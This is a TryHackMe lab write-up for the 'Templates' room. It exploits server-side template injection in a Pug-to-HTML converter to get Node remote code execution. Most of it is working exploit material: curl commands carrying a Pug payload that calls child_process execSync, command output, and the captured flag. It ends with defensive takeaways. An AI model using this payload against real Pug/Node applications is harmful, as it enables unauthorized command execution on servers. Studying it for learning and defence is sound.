# TryHackMe — Templates

> A "Pug to HTML converter" that compiles your input as a **Pug (Jade) template** server-side. Because the whole textarea is fed to `pug.render`, it's not just expression injection — it's arbitrary Node code execution, straight to the flag.

## Recon

```
5000/tcp  Node/Express (X-Powered-By: Express) — "PUG to HTML Converter"
```

The page is a CodeMirror editor that POSTs your Pug to `/render`:

```html
<form action="/render" method="post">
  <textarea name="template">doctype html</textarea>
</form>
```

Whatever you submit in `template` is compiled and rendered as Pug — classic SSTI, and since Pug lets you embed JavaScript, it's RCE.

## Exploitation

Pug executes inline JS on lines starting with `-`, and outputs with `=`. `global` is available in the compiled function, so `global.process.mainModule.require('child_process')` gives you `execSync`.

**Locate the flag** (app runs in `/usr/src/app`):

```bash
IP=<target-ip>; P=5000
curl -s http://$IP:$P/render --data-urlencode $'template=- var x = global.process.mainModule.require(\'child_process\').execSync(\'ls -la\').toString()\npre= x' | sed 's/<[^>]*>/ /g'
```

```
app.js  flag.txt  node_modules  package.json  views
```

**Read it:**

```bash
curl -s http://$IP:$P/render --data-urlencode $'template=- var x = global.process.mainModule.require(\'child_process\').execSync(\'cat flag.txt\').toString()\npre= x' | sed 's/<[^>]*>/ /g'
```

```
flag{3cfca66f3611059a0dfbc4191a0803b2}
```

**Flag → `flag{3cfca66f3611059a0dfbc4191a0803b2}`**

> The error pages are a gift: a failed command prints a full Node stack trace (`/usr/src/app/app.js`, `pug-runtime/wrap.js`), confirming the engine and the working directory.

### The payload, readable

```pug
- var x = global.process.mainModule.require('child_process').execSync('cat flag.txt').toString()
pre= x
```

Two top-level lines: one inline-JS statement that runs the command, one output tag that prints the result. (In `curl`, `$'...\n...'` embeds the newline Pug needs between the two lines.)

## Takeaways

- **Compiling user input as a template is RCE, not XSS.** When the sink is `pug.render(userInput)` (or Jinja2 `render_template_string`, ERB, etc.), the attacker controls code, not just data. Never pass user input as the template body — render a fixed template and pass user data as *locals*.
- **Pug/Jade SSTI → Node RCE** via `global.process.mainModule.require('child_process').execSync(...)`. Confirm first with `p= 7*7` → `49`.
- **Verbose error pages leak everything** — engine, file paths, working directory. Disable stack traces in production.
